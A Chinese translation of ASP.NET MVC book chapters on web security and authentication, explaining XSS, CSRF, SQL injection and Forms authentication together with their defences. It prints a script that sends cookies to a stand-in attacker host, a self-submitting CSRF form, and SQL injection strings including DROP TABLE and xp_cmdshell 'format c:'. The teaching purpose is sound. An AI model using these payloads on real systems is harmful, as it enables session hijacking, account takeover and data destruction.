# 安全性与漏洞

如果攻击者能够获取这些 Cookie，他们就可以将其包含在对我们服务器的请求中，并冒充我们的用户。第三方本应无法读取与我们域名关联的 Cookie，因为现代浏览器能很好地阻止一个站点的 JavaScript 访问另一个站点的 Cookie。但如果攻击者能够将脚本注入到我们的某个页面中，浏览器就会认为该脚本*是*我们应用程序的一部分，并授予其访问会话 Cookie 的权限。一旦发生这种情况，攻击者就能非常轻松地将 Cookie 发送回其服务器：

```html
<script>
var img = document.createElement("IMG");
img.src = "http://attacker/receiveData?cookies=" + encodeURI(document.cookie);
document.body.appendChild(img);
</script>
```

无论我们多么小心地避免 XSS 漏洞，也永远无法完全确信已经覆盖了所有漏洞。因此，增加额外的防御层来防止会话劫持是既有用又明智的做法。

### 通过客户端 IP 地址检查进行防御

如果我们在会话开始时记录每个客户端的 IP 地址，就可以拒绝任何来自不同 IP 地址的请求。这将显著降低会话劫持的威胁。

这种技术的麻烦在于，在会话过程中，客户端 IP 地址有可能会因正当理由而发生变化。用户可能无意中断开与 ISP 的连接，然后片刻后自动重新连接，并被分配一个不同的 IP 地址。或者，他们的 ISP 可能通过一组负载均衡的代理服务器处理所有 HTTP 流量，导致会话中的每个请求都来自不同的 IP 地址。只有在某些特定的企业局域网场景中，你才能要求客户端 IP 地址保持不变，因为你知道底层网络能够支持这一点。在处理公共互联网时，应避免使用此技术。

### 通过在 Cookie 上设置 `HttpOnly` 标志进行防御

2002 年，微软为 Internet Explorer 增加了一项宝贵的安全功能：`HttpOnly` Cookie。此后，该功能也作为事实标准被其他浏览器所采纳。

其思路很简单：用 `HttpOnly` 标志标记一个 Cookie，浏览器就会对 JavaScript 隐藏其存在，但仍会在所有 HTTP 请求中发送该 Cookie。这可以防止前面提到的“发送回服务器”的 XSS 攻击，同时允许 Cookie 按预期用途用于 Web 服务器的会话跟踪和身份验证。

作为一条简单的规则，除非你有特定且罕见的原因需要从客户端的 JavaScript 中访问 Cookie，否则请将所有敏感 Cookie 标记为 `HttpOnly`。ASP.NET 默认将 `ASP.NET_SessionId` 和 `.ASPXAUTH` 标记为 `HttpOnly`，因此表单身份验证自动得到了相当好的保护。你可以按如下方式在设置其他 Cookie 时应用此标志：

```csharp
Response.Cookies.Add(new HttpCookie("MyCookie")
{
    Value = "my value",
    HttpOnly = true
});
```

这并非防止 Cookie 窃取的完全防御措施，因为你可能仍然会在其他地方无意中暴露 Cookie 内容。例如，如果你有一个错误处理页面，将传入的 HTTP 标头显示为调试辅助信息，那么跨站脚本可以轻松地强制触发错误，并从响应页面中读取 Cookie 值。

### 跨站请求伪造

由于 XSS 吸引了所有注意力，许多 Web 开发人员忘记考虑一种同样具有破坏性（甚至更简单）的攻击形式：CSRF。这是一种如此基本且明显的攻击，以至于经常被忽视。

考虑一个典型的网站，它允许登录的成员通过一个名为 `UserProfileController` 的控制器来管理他们的个人资料：

```csharp
public class UserProfileController : Controller {
    public ViewResult Edit() {
        // 显示个人资料编辑界面
        var userProfile = GetExistingUserProfile();
        return View(userProfile);
    }

    [HttpPost]
    public ActionResult Edit(string email, string hobby) {
        // 这里我们手动将传入的数据应用到模型对象上
    }
}
```



```csharp
// 使用模型绑定效果相同

var userProfile = GetExistingUserProfile();

userProfile.Email = email;

userProfile.Hobby = hobby;

SaveUserProfile(userProfile);

return RedirectToAction("Index", "Home");

}

private UserProfile GetExistingUserProfile() { /* 省略 */ }

private void SaveUserProfile(UserProfile profile) { /* 省略 */ }

}
```

访客首先访问无参数的 `Edit()` 操作方法，该方法会在 `<form>` 中显示用户当前的个人资料详情，然后用户提交表单至处理 POST 请求的 `Edit()` 方法。处理 POST 请求的 `Edit()` 操作方法接收提交的数据并将其保存到网站数据库中。此处不存在 XSS 漏洞。

### 攻击

这看起来似乎无害，是我们日常可能实现的功能。但不幸的是，攻击者只需诱使用户访问以下托管在外部域名上的 HTML 页面，就能发起毁灭性攻击：

```html
<body onload="document.getElementById('fm1').submit()">

<form id="fm1" action="http:// *你的网站*/UserProfile/Edit" method="post">

<input name="email" value="hacker@somewhere.evil" />

<input name="hobby" value="篡改网站" />

</form>

</body>
```

当攻击页面加载时，它会直接向处理 POST 请求的 `Edit()` 操作方法发送一个有效的表单提交。假设我们使用基于 Cookie 的身份验证系统，且访客当前持有有效的身份验证 Cookie，那么浏览器会将该 Cookie 随请求一同发送，我们的服务器会像处理用户本人意图一样处理该请求。此时受害者的个人资料邮箱地址被设置为攻击者控制的地址。攻击者随后可利用您的"忘记密码"功能，接管账户及其包含的所有隐私信息或管理权限。

这种攻击可以轻易隐藏其行为，例如通过 Ajax（即使用 `XMLHttpRequest`）静默提交 POST 请求。

如果这个例子对您来说不够直观，请思考一下：通过单个 HTTP 请求，攻击者能在您的应用中执行哪些操作？他们能否购买商品、删除项目、进行金融交易、发布文章、解雇员工，甚至发射导弹？

### 防御

防御 CSRF 攻击主要有两种策略：

- **验证传入的 HTTP `Referer` 标头**：大多数 Web 浏览器在发起 HTTP 请求时，会通过名为 `Referer` 的 HTTP 标头发送来源 URL（在 ASP.NET 中，该属性名为 `Request.UrlReferrer`——是的，*referrer* 才是正确拼写）。如果我们检查该标头发现其引用了意外的第三方域名，即可判定为跨站请求。

  但浏览器并非必须发送此标头（例如，使用 `META HTTP-EQUIV="refresh"` 指令后大多数浏览器不会发送），且部分用户为保护隐私会禁用此功能。

  总体而言，这是一种较弱的解决方案。

- **要求在敏感请求中包含用户专属令牌**：例如，要求用户在每次表单提交时输入账户密码，第三方将无法伪造有效的跨站提交（因为他们不知道每个用户的账户密码）。但这会严重影响用户体验。

  更好的方案是让服务器生成一个秘密的用户专属令牌，将其放入隐藏表单字段，并在表单提交时验证令牌是否存在且正确。MVC 框架已为此技术提供了现成的实现。

### 使用防伪助手预防 CSRF

通过结合使用 MVC 框架的 `Html.AntiForgeryToken()` 辅助方法和 `[ValidateAntiForgeryToken]` 筛选器，我们可以检测并阻止 CSRF 攻击。要保护特定 HTML 表单，请在表单内包含 `Html.AntiForgeryToken()`。示例如下：

```csharp
@using(Html.BeginForm()) {

    @Html.AntiForgeryToken()

    <!-- 表单其余部分 -->

}
```

这将生成类似以下内容：



```html
<form action="/UserProfile/Edit" method="post">
    <input name="__RequestVerificationToken" type="hidden" value="B0aG+O+Bi/5..." />
    <!-- 表单其余部分在此处 -->
</form>

同时，`Html.AntiForgeryToken()` 会给访问者一个名称以 `__RequestVerificationToken` 开头的 cookie。该 cookie 包含与对应隐藏字段相同的随机值，该值在访问者的浏览会话期间保持不变。

接下来，我们必须通过添加 `[ValidateAntiForgeryToken]` 属性到目标操作方法，来验证传入的表单提交。示例如下：

```csharp
[HttpPost]
[ValidateAntiForgeryToken]
public ActionResult Edit(string email, string hobby)
{
    // 其余代码不变
}
```

`[ValidateAntiForgeryToken]` 是一个授权筛选器，它检查传入请求是否包含名为 `__RequestVerificationToken` 的 `Request.Form` 条目，请求是否带有对应名称的 cookie，以及它们的随机值是否匹配。如果不匹配，它会抛出异常（提示“未提供或提供的防伪令牌无效”），并阻止该请求。

这可以防止 CSRF，因为即使潜在受害者拥有有效的 `__RequestVerificationToken` cookie，攻击者也不知道其随机值，因此无法在隐藏表单字段中提供有效的令牌。合法访问者不会受到干扰——该机制完全静默运行。MVC 框架的防伪系统还具有其他一些便捷功能：

- 防伪 cookie 的名称带有一个后缀，该后缀根据应用程序虚拟目录的名称而变化。这可以防止不相关的应用程序意外相互干扰。
- `Html.AntiForgeryToken()` 接受可选的 `path` 和 `domain` 参数；这些是标准的 HTTP cookie 参数，用于控制哪些 URL 可以查看该 cookie。例如，除非你特别设置 `path` 值，否则防伪 cookie 将对托管在你域上的所有应用程序可见（对于大多数应用程序，此行为是正常的）。
- `__RequestVerificationToken` 隐藏字段值包含一个随机组件（与 cookie 中的匹配），但这还不是全部。如果用户已登录，则隐藏字段值还将包含其用户名（从 `HttpContext.User.Identity.Name` 获取并加密）。`[ValidateAntiForgeryToken]` 会检查此值是否与登录用户匹配。这增加了保护，以防攻击者能够以某种方式在你的域上向受害者的浏览器写入（但无法读取）cookie，并尝试重用一个为不同用户生成的令牌。

## 第 21 章 ■ 安全与漏洞

这种阻止 CSRF 的方法效果很好，但你应该注意一些限制：

- 合法访问者的浏览器必须接受 cookie。否则，`[ValidateAntiForgeryToken]` 将始终拒绝他们的表单提交。
- 它仅适用于以 POST 请求提交的表单，不适用于 GET 请求。如果你遵循 HTTP 指南（该指南指出 GET 请求应为只读，即不应永久更改任何内容，例如数据库中的记录），这不会造成太大问题。这些指南在第 11 章中讨论过。
- 如果你的域上存在任何 XSS 漏洞，则很容易被绕过。任何此类漏洞都允许攻击者读取任意受害者的当前 `__RequestVerificationToken` 值，然后利用它伪造有效的提交。因此，请务必留意这些 XSS 漏洞！

### SQL 注入

你可能对 SQL 注入有所了解。以防万一你不了解，请考虑以下存在漏洞的操作方法示例：

```csharp
[HttpPost]
public ActionResult LogIn(string username, string password) {
    string sql = string.Format(
        "SELECT 1 FROM [Users] WHERE Username='{0}' AND Password='{1}'",
        username, password);
    // 假设你有一个工具类来执行 SQL 查询，如下所示
    DataTable results = MyDatabase.ExecuteCommand(new SqlCommand(sql));
    if (results.Rows.Count > 0) {
        // 登录用户
        FormsAuthentication.SetAuthCookie(username, false);
        return RedirectToAction("Index", "Home");
    } else {
```



`TempData["message"] = "抱歉，登录失败，请重试。";`

`return RedirectToAction("LoginPrompt");`

`}`

`}`

### 攻击

问题代码在于动态构建并执行 SQL 查询的部分（以粗体显示）。它完全没有尝试验证或编码用户提供的用户名或密码值，因此攻击者只需提供密码 `blah' OR 1=1 --`，就能轻松以任意账户登录，因为生成的查询语句如下：

`SELECT 1 FROM [Users] WHERE Username='anyone' AND Password='blah' OR 1=1 --'`

更糟糕的是，攻击者可能提供包含 `'; DROP TABLE [Users] --` 的用户名或密码，甚至更恶劣的 `'; EXEC xp_cmdshell 'format c:' --`。虽然对 SQL Server 用户账户权限的严格限制可能限制潜在的破坏范围，但从根本上说，这是一种非常危险的情况。

### 使用参数化查询进行防御

解决方案是使用 SQL Server 的*参数化查询*，而不是纯动态查询。存储过程是参数化查询的一种形式，但直接从 C# 代码发送参数化查询同样有效。示例如下：

```
string query = "SELECT 1 FROM [Users] WHERE Username=@username AND Password=@pwd";
SqlCommand command = new SqlCommand(query);
command.Parameters.Add("@username", SqlDbType.NVarChar, 50).Value = username;
command.Parameters.Add("@pwd", SqlDbType.NVarChar, 50).Value = password;
DataTable results = MyDatabase.ExecuteCommand(command);
```

这将参数值置于查询的可执行结构之外，巧妙地避免了精心构造的参数值被解释为可执行 SQL 的可能性。

### 使用对象关系映射进行防御

SQL 注入漏洞极具破坏性，但在新构建的应用程序中，它们已不再是那么常见的问题。原因之一是大多数 Web 开发人员现在已充分认识到这种危险，另一个原因是我们的现代编程平台通常包含内置保护。

如果你的数据访问代码基于几乎任何对象关系映射（ORM）工具构建，例如实体框架（我们在第 7 章中见过），所有查询都将作为参数化查询发送。除非你做了异常危险的事情——例如，通过字符串拼接动态构造非参数化的实体 SQL 查询——否则 SQL 注入的危险就会消失。

### 安全使用 MVC 框架

到目前为止，你已经了解了 Web 应用程序安全中的一般问题，并在 ASP.NET MVC 的背景下看到了攻击和防御。这是一个很好的开始，但要确保你的 MVC 应用程序是安全的，你需要牢记一些与 MVC 框架本身误用相关的危险。

### 不要意外暴露操作方法

控制器类上的任何公共方法默认都是操作方法，并且根据你的路由配置，可能被互联网上的任何人调用。这并不总是程序员的本意。例如，在以下控制器中，只有 `Change()` 方法应该是可访问的：

```
public class PasswordController : Controller {
    public ActionResult Change(string oldpwd, string newpwd, string newpwdConfirm) {
        string username = HttpContext.User.Identity.Name;
        // 检查请求是否合法
        if ((newpwd == newpwdConfirm) && MyUsers.VerifyPassword(username, oldpwd))
            DoPasswordChange(username, newpwd);
        // ... 现在重定向或渲染视图 ...
    }

    public void DoPasswordChange(string username, string newpassword) {
        // 请求已在上面验证过
        User user = MyUsers.GetUser(username);
        user.SetPassword(newpassword);
        MyUsers.SaveUser(user);
    }
}
```

在这里，心不在焉的程序员（或心怀不满的员工）将 `DoPasswordChange()` 标记为 public（你经常输入它，有时手指会快过大脑），从而创建了一个隐蔽的后门。外部人员可以直接调用 `DoPasswordChange()` 来更改任何人的密码。

通常，没有充分的理由将控制器方法设为公共，除非它们旨在作为操作方法，因为可重用代码应放入你的领域模型或服务类中，而不是控制器类中。但是，如果你确实希望在控制器上有一个不暴露为操作方法的公共方法，那么请记得使用 `[NonAction]` 属性：

```
[NonAction]
public void DoPasswordChange(string username, string newpassword) {
    /* 其余代码不变 */
}
```

有了 `[NonAction]`，MVC 框架将不允许此特定方法匹配并服务任何传入请求。当然，你仍然可以从其他代码中调用该方法。

### 不允许模型绑定更改敏感属性

我们在第 17 章中提到了这个潜在风险，但这里快速提醒一下。当模型绑定填充对象时——无论是你作为操作方法参数接收的对象，还是你明确要求模型绑定器更新的对象——默认情况下，它会为传入请求指定值的*每个*对象属性写入一个值。

例如，如果你的操作方法接收一个 `Booking` 类型的对象，其中 `Booking` 有一个名为 `DiscountPercent` 的 `int` 属性，那么一个狡猾的访问者可以在 URL 后附加 `?DiscountPercent=100`，从而以你的代价获得一个非常便宜的假期。为了防止这种情况，你可以使用 `[Bind]` 属性设置一个白名单，限制模型绑定允许填充哪些属性：

```
public ActionResult Edit([Bind(Include = "NumAdults, NumChildren")] Booking booking) {
    // ... 等等 ...
}
```

或者，你可以使用 `[Bind]` 设置一个黑名单，列出模型绑定*不允许*填充的属性。更多细节请参见第 17 章。

### 总结

在本章中，你了解到 HTTP 请求很容易被操纵或伪造，因此你必须保护你的应用程序，而不能依赖服务器外部发生的任何事情。你了解了当今使用的最常见的攻击向量，包括跨域攻击，以及如何防御你的应用程序免受这些攻击。

## 第 22 章：身份验证与授权

MVC 框架构建在 ASP.NET 之上，当然，ASP.NET 构建在 .NET 框架之上，并与 IIS 紧密集成。底层 ASP.NET 和 .NET 框架中的许多功能在构建 Web 应用程序时可能很有用，在本章中，我们将介绍与身份验证和授权相关的功能。

ASP.NET 是一个丰富而复杂的平台，当然，在一本专注于 MVC 框架的书中，我们根本没有涉及许多功能。如果你想超越 MVC 并查看更广泛的主题，那么 Adam 写了几本书，你可能会觉得有用：*Pro ASP.NET 4 in C# 2010*（与 Matt MacDonald 合著）和 *ASP.NET in Context*；两者均由 Apress 出版。

### 使用 Windows 身份验证

在软件术语中，*身份验证*意味着确定某人是谁。这与*授权*完全分开，授权意味着确定是否允许某人做某事。授权通常发生在身份验证之后。相应地，ASP.NET 的身份验证功能仅涉及安全地识别你网站的访问者，并建立一个安全上下文，在该上下文中你可以决定允许该特定访问者做什么。

最简单的身份验证方法是将任务委托给 IIS（但正如我们将解释的，这通常仅适用于 Intranet 应用程序）。我们在应用程序的 `Web.config` 文件中启用 Windows 身份验证，如清单 22-1 所示。或者，如果我们使用 Intranet 应用程序项目模板创建新的 ASP.NET MVC 项目，Visual Studio 会默认设置此配置。

*清单 22-1. 启用 Windows 身份验证*

```
<configuration>
  <system.web>
    <authentication mode="Windows" />
  </system.web>
</configuration>
```



### Windows 身份验证

Windows 身份验证是最简单的身份验证技术，原因有二。首先，我们无需定义和管理用户账户；这些账户继承自操作系统，因此我们可以访问 Windows 所使用的任何配置，包括复杂的 Active Directory 部署。

其次，我们无需创建像第 9 章演示过的那种账户控制器，本章稍后讨论 Forms 身份验证时还会再次提及。

使用 Windows 身份验证时，ASP.NET 依赖 IIS 来验证用户的请求。这可以通过多种不同的模式实现，如表 22-1 所述。

![Image 216](img/index-722_1.png)

**表 22-1.** IIS 身份验证模式

| 身份验证模式 | 描述 |
| --- | --- |
| 匿名身份验证 | 允许任何用户无需提供用户名和密码即可访问内容；该模式在 IIS 7 上默认启用。 |
| 基本身份验证 | 要求用户提供服务器上某个账户的有效用户名和密码；用户提供的凭据以明文形式从浏览器发送到服务器，因此此模式应仅通过 SSL 连接使用。 |
| 摘要身份验证 | 要求用户提供有效的用户名和密码，这些信息通过加密安全的哈希码从浏览器传输到服务器。这比基本身份验证模式更安全，但仅在服务器是域控制器时有效。 |
| Windows 身份验证 | 用户的身份通过 Windows 域透明地建立，无需用户提供任何凭据。透明性要求客户端和服务器位于同一域或具有信任关系的域中。如果无法建立域信任，则会提示用户输入用户名和密码。此模式广泛用于企业局域网，但不适合面向 Internet 的应用程序。 |

我们可以使用 IIS 管理器中的身份验证功能选择启用哪些模式。选择要配置的网站，然后双击 `IIS` 功能组中出现的 `身份验证` 图标。身份验证模式可以启用和禁用，如图 22-1 所示。

*图 22-1.* IIS 身份验证功能

![Image 217](img/index-723_1.jpg)

如果我们希望限制访问，使得对所有内容的请求都需要身份验证，则必须禁用匿名身份验证功能。如果我们希望限制对应用程序某些部分的访问，则可以保持 `匿名身份验证` 选项启用，并对操作和控制器应用身份验证过滤器，如第 13 章所述。

如果某些身份验证选项未显示，则必须运行服务器管理器工具，并使用 `Web 服务器 (IIS) 角色` 设置的 `添加角色服务` 选项。我们所需的角色可以在 `安全` 部分找到，如图 22-2 所示。

*图 22-2.* 添加 Web 服务器角色功能

如果你在企业内部网中部署应用程序，并且存在已建立的域基础架构，那么 Windows 身份验证（更广泛的功能，而非特定的 IIS 模式）会非常有用。用户无需管理重复的凭据集，我们也无需管理账户的创建和删除。

这种身份验证形式对于面向 Internet 的应用程序效果不佳。我们*可以*在 Windows 域中为 Internet 用户创建账户，但你不太可能想为每个来自公共互联网的访客提供 Windows 域账户，因此大多数 ASP.NET 应用程序倾向于改用 Forms 身份验证。

### 使用 Forms 身份验证

Forms 身份验证非常适合用于面向 Internet 的应用程序。它的设置比 Windows 身份验证稍微复杂一些，但一旦一切就绪，灵活性会大得多。



Forms Authentication 的安全性依赖于一个名为 `.ASPXAUTH` 的加密浏览器 Cookie。如果你查看 `.ASPXAUTH` Cookie 的内容（无论是使用 Fiddler 之类的工具，还是查看浏览器的 Cookie 缓存），你会看到类似于清单 22-2 的内容。

*清单 22-2. `.ASPXAUTH` Cookie 示例*

```
9CC50274C662470986ADD690704BF652F4DFFC3035FC19013726A22F794B3558778B12F799852B2E84
D34D79C0A09DA258000762779AF9FCA3AD4B78661800B4119DD72A8A7000935AAF7E309CD81F28
```

如果将此值传递给 `FormsAuthentication.Decrypt` 方法，我们可以获得一个 `FormsAuthenticationTicket` 对象，该对象具有表 22-2 中所示的属性。

*表 22-2. 身份验证 Cookie 对象的属性和值*

| 属性 | 类型 | 值 |
| :--- | :--- | :--- |
| `Name` | `string` | `Admin` |
| `CookiePath` | `string` | `/` |
| `Expiration` | `DateTime` | `3/20/2011 12:38:54 PM` |
| `Expired` | `bool` | `False` |
| `IsPersistent` | `bool` | `False` |
| `IssueDate` | `DateTime` | `3/18/2011 12:38:54 PM` |
| `UserData` | `string` | `(Empty String)` |
| `Version` | `int` | `2` |

我们通过登录本书第一部分创建的 SportsStore 应用程序的管理区域获得了这些值。

Cookie 中编码的关键属性是 `Name`。这是将与用户发出的请求关联的身份标识。此系统的安全性来自于 Cookie 数据是使用我们服务器的 `machine keys` 进行加密和签名的。这些密钥由 IIS 自动生成，没有这些密钥，就无法读取或修改 Cookie 中包含的身份验证信息。

第 22 章 ■ 身份验证与授权

■ **提示** 当将使用 Forms Authentication 的应用程序部署到服务器场时，我们必须确保请求始终返回到生成 Cookie 的服务器（称为 *亲和性*），或者确保所有服务器具有相同的 `machine keys`。可以使用 IIS 管理器中的 `Machine Keys` 选项（该图标位于 `ASP.NET` 部分）生成和配置密钥。

设置 Forms Authentication

当我们使用 Internet 应用程序项目模板创建新的 MVC Framework 应用程序时，Visual Studio 模板默认启用 Forms Authentication。清单 22-3 显示了 `Web.config` 文件的相关部分。

*清单 22-3. 在 Web.config 中启用 Forms Authentication*

```xml
<authentication mode="Forms">
  <forms loginUrl="~/Account/LogOn" timeout="2880" />
</authentication>
```

这种简单的配置适用于大多数应用程序，但为了获得更多控制，我们可以在 `Web.config` 文件的 `forms` 节点上定义其他属性。表 22-3 描述了其中最有用的属性。

*表 22-3. 身份验证 Cookie 对象的属性和值*

| 属性 | 默认值 | 描述 |
| :--- | :--- | :--- |
| `name` | `.ASPXAUTH` | 用于存储身份验证票据的 Cookie 的名称。 |
| `timeout` | `30` | 身份验证 Cookie 过期的时间（以分钟为单位）。请注意，这是在服务器端强制执行的，而不是在客户端：身份验证 Cookie 的加密数据包包含过期信息。 |
| `slidingExpiration` | `true` | 如果为 `true`，ASP.NET 将在每次请求时续订身份验证票据。这意味着它不会过期，直到最近一次请求后的 `timeout` 分钟。 |
| `domain` | `None` | 如果设置，则将身份验证 Cookie 分配给给定的域。这使得跨子域共享身份验证 Cookie 成为可能（例如，如果你的应用程序托管在 `www.example.com`，则将域设置为 `.example.com` 以在 `example.com` 的所有子域之间共享 Cookie）。 |
| `path` | `/` | 这将设置身份验证 Cookie 仅发送到指定路径以下的 URL。这允许你在同一域上托管多个应用程序，而不会将一个应用程序的身份验证 Cookie 暴露给另一个应用程序。 |
| `loginUrl` | `/login.aspx` | 当 Forms Authentication 需要用户登录时，它会将访问者重定向到此 URL。 |



### `cookieless UseDeviceProfile`

启用无 Cookie 身份验证；我们将在本章后面部分回到这个主题。

### `requireSSL false`

如果设置为 `true`，则表单身份验证会在其身份验证 Cookie 上设置“安全”标志，这会告知浏览器仅在通过 SSL 加密的请求中传输该 Cookie。

> **警告** 我们强烈建议您设置 `requireSSL` 选项，以便身份验证 Cookie 仅通过 SSL 连接传输。尽管身份验证 Cookie 的内容是加密的，但 Cookie 本身仍可能被复制并用于执行我们在第 21 章中描述的会话劫持变体。

作为编辑 `Web.config` 文件的替代方案，我们可以使用 IIS 管理器工具中的 `Authentication` 选项来配置表单身份验证。这与我们之前用于配置 Windows 身份验证的工具相同。确保已启用表单身份验证，然后单击 `Edit` 配置设置，如图 22-3 所示。

![Image 218](img/index-727_1.png)

*图 22-3. 使用 IIS 管理器身份验证功能配置表单身份验证*

在 `Web.config` 文件中启用表单身份验证后，当未经身份验证的访问者尝试访问任何标记有 `[Authorize]` 的控制器或操作（或任何返回 `HttpUnauthorizedResult` 的操作）时，他们将被重定向到我们指定的登录 URL。

### 处理登录尝试

自然，我们需要添加一个合适的控制器来处理对登录 URL 的请求。否则，访问者只会收到一个 `404 - Not Found` 错误。该控制器必须执行以下操作：

1.  显示登录提示。
2.  接收登录尝试。
3.  验证传入的凭据。
4.  如果凭据有效，则调用 `FormsAuthentication.SetAuthCookie()`，这将为访问者提供一个身份验证 Cookie。然后，将访问者重定向离开登录页面。
5.  如果凭据无效，则重新显示登录屏幕并附带适当的错误消息。

我们在第 9 章的 SportsStore 应用程序中创建了一个简单的账户控制器实现。（您可以通过使用 Internet 应用程序模板创建一个新的 MVC 3 项目并查看 `AccountController` 类来查看更全面的实现。）

### 使用无 Cookie 表单身份验证

表单身份验证系统支持一种*无 Cookie* 模式，在该模式下，身份验证票据通过嵌入到 URL 中而不是 Cookie 中来保存。数据仍然经过签名和加密，但作为 URL 的一部分发送到服务器。只要浏览器发出的每个请求都包含身份验证数据，用户就能获得与使用 Cookie 时相同的应用程序体验。

大多数用户，尤其是互联网应用程序的用户，已经习惯了需要 Cookie。例如，许多网站除非用户启用 Cookie，否则不允许用户登录。如果这种方法不适合我们的情况，那么我们可以在 `Web.config` 文件中启用无 Cookie 身份验证，如清单 22-4 所示。

*清单 22-4. 启用无 Cookie 身份验证*

```
<authentication mode="Forms">
  <forms loginUrl="~/Account/LogOn" timeout="2880" cookieless="UseUri">
  </forms>
</authentication>
```

当用户登录时，他们将被定向到如下所示的 URL：

`/(F(nMD9DiT464AxL7nlQITYUTT05ECNIJ1EGwN4CaAKKze-9ZJq1QTOK0vhXTx0fWRjAJdgSYojOYyhDilHN4SRb4fgGVcn_fnZU0x55I3_Jes1))/Home/ShowPrivateInformation`

如果仔细观察，您会发现该 URL 遵循以下模式：

`/(F(authenticationData))/ *normalUrl*`

我们无需在应用程序或配置中采取任何特殊步骤。路由系统负责处理这些 URL 的转换，使得我们的路由配置能够适应任何变化，并且 HTML 辅助方法会在视图中自动生成此类 URL。

我们不建议您使用无 Cookie 身份验证。但如果您确实使用，应该意识到它伴随着一系列严重问题。无 Cookie 身份验证非常脆弱：如果我们的应用程序生成的单个链接不包含身份验证信息，那么用户可能会突然被登出。它也可能不安全。如果一个用户复制了您应用程序的 URL 并与另一个用户共享，那么第一个用户的会话将被劫持。此外，如果您依赖从第三方服务器获取的内容，那么身份验证数据将通过浏览器的 `Referer` 标头发送给第三方。最后，它只是纯粹的丑陋。为支持无 Cookie URL 而生成的 URL 既不可读也不美观。

### 使用成员资格、角色和配置文件

在 SportsStore 实现中，我们将用户凭据存储在 `Web.config` 文件中。对于用户列表不太可能随时间变化的小型简单应用程序，将凭据存储在 `Web.config` 中是可以接受的，但这种方法有两个显著的局限性。

第一个问题是，任何能够读取 `Web.config` 文件的人都可能能够破解密码，即使密码是使用加密哈希而不是明文存储的（如果您不相信，请为典型密码创建一些哈希码，然后在 Google 上搜索每个哈希码；至少破解其中一个密码不会花费太多精力）。

第二个问题是管理。当用户数量很少时，将凭据放入 `Web.config` 文件是可行的，但当有数百或数千个用户时，管理起来是不可能的。除了正确编辑包含无数条目的文件的困难之外，请记住，一旦我们更改 `Web.config`，IIS 将重新启动应用程序。这将重置所有活动会话，用户将丢失他们在应用程序中的进度。

正如您所料，ASP.NET 框架为这些问题提供了一个解决方案——一个标准化的用户帐户系统，支持所有常见的用户帐户任务，包括注册、管理密码和设置个人偏好。有三个关键功能领域：

- *成员资格*，涉及注册用户帐户以及访问帐户详细信息和凭据的存储库
- *角色*，涉及将用户放入一组（可能重叠的）组中，通常用于授权
- *配置文件*，允许您按用户存储任意数据（例如，个人偏好）

ASP.NET 为这三个领域中的每一个都提供了一些标准实现，但如果需要，我们可以通过*提供程序*系统与我们自己的自定义实现混合搭配。有内置的提供程序可以以不同方式存储数据，包括 SQL Server 和 Active Directory。

使用内置的成员资格、角色和配置文件提供程序有一些坚实的优势：

-   微软已经经历了漫长的研究和设计过程，提出了一个在许多情况下都能很好工作的系统。即使您只使用 API（提供您自己的存储和 UI），您也是在遵循一个合理的设计。
-   对于简单的应用程序，内置的存储提供程序消除了管理您自己数据访问的工作。鉴于 API 提供的清晰抽象，您将来可以升级到使用自定义存储提供程序，而无需更改任何 UI 代码。
-   API 在所有 ASP.NET 应用程序之间共享，因此您可以在项目之间重用任何自定义提供程序或 UI 组件。
-   它与 ASP.NET 的其余部分集成良好。例如，`User.IsInRole()` 是许多授权系统的基础，它从您选择的角色提供程序获取角色数据。

当然，也有缺点：

-   内置的 SQL 存储提供程序需要直接访问您的数据库，这


# 身份验证与授权

如果你对领域模型有深刻理解，或在其他项目中使用了特定的 ORM 技术，那么内置的 SQL 存储提供程序会要求一种特定的数据架构，这种架构很难与你应用程序的其他数据架构共享。ASP.NET 随身份验证提供程序一起提供的 Web Forms 控件在 MVC 应用程序中无法使用，因此我们需要创建自己的用户界面。

我们认为遵循 API 是值得的，因为它提供了良好的关注点分离，并且与 ASP.NET 框架的其他部分完美集成。但除了小型和简单的项目外，我们建议你实现自己的提供程序。

### 设置和使用成员资格

该框架提供了针对 SQL Server（`SqlMembershipProvider`）和 Active Directory（`ActiveDirectoryMembershipProvider`）的成员资格提供程序。在本节中，我们将演示如何设置最常用的`SqlMembershipProvider`。此外，还有第三方提供的提供程序，包括基于 Oracle、NHibernate 和 XML 文件的提供程序，不过我们不会在此演示。

> **提示** 角色通过授权过滤器应用于 MVC 框架应用程序。有关使用角色进行授权的更多详细信息和示例，请参阅第 13 章。

### 设置 SqlMembershipProvider

当我们使用 Internet 应用程序模板创建新的 MVC 项目时，Visual Studio 会默认配置应用程序使用`SqlMembershipProvider`类。你可以在清单 22-5 中看到这一点，其中我们展示了为新项目创建的`Web.config`文件中的相关部分。

*清单 22-5. 新项目中的默认成员资格提供程序配置*

```
<configuration>
  <connectionStrings>
    <add name="ApplicationServices"
         connectionString="data source=.\SQLEXPRESS;Integrated Security=SSPI;
                           AttachDBFilename=|DataDirectory|aspnetdb.mdf;User Instance=true"
         providerName="System.Data.SqlClient" />
  </connectionStrings>
  ...
  <system.web>
    <membership>
      <providers>
        <clear/>
        <add name="AspNetSqlMembershipProvider"
             type="System.Web.Security.SqlMembershipProvider"
             connectionStringName="ApplicationServices"
             enablePasswordRetrieval="false"
             enablePasswordReset="true"
             requiresQuestionAndAnswer="false"
             requiresUniqueEmail="false"
             maxInvalidPasswordAttempts="5"
             minRequiredPasswordLength="6"
             minRequiredNonalphanumericCharacters="0"
             passwordAttemptWindow="10"
             applicationName="/" />
      </providers>
    </membership>
  </system.web>
</configuration>
```

`Empty`模板不包含这些配置元素，因此我们必须手动添加它们。

### 将 SqlMembershipProvider 与 SQL Server Express 一起使用

SQL Server Express 支持一种称为*用户实例*数据库的功能。这些数据库在使用前无需配置。我们只需打开与 SQL Server Express 的连接，指定的`.mdf`文件就会自动创建（如果已存在则加载）。这可能是一种便捷的数据库处理方式，因为我们无需担心在 SQL Server Management Studio 中创建用户帐户、分配数据库访问权限以及执行通常所需的其他数据库设置任务。

你可以在清单 22-5 中看到用户实例数据库的配置方式。Visual Studio 放入`Web.config`的连接字符串指定`User Instance`为`true`，并且 SQL Server Express 应使用名为`aspnetdb.mdf`的文件。连接字符串中的`|DataDirectory|`部分指定该文件将在项目`App_Data`目录中创建。

ASP.NET 将负责创建数据库的表和存储过程，以支持成员资格、角色和配置文件功能。

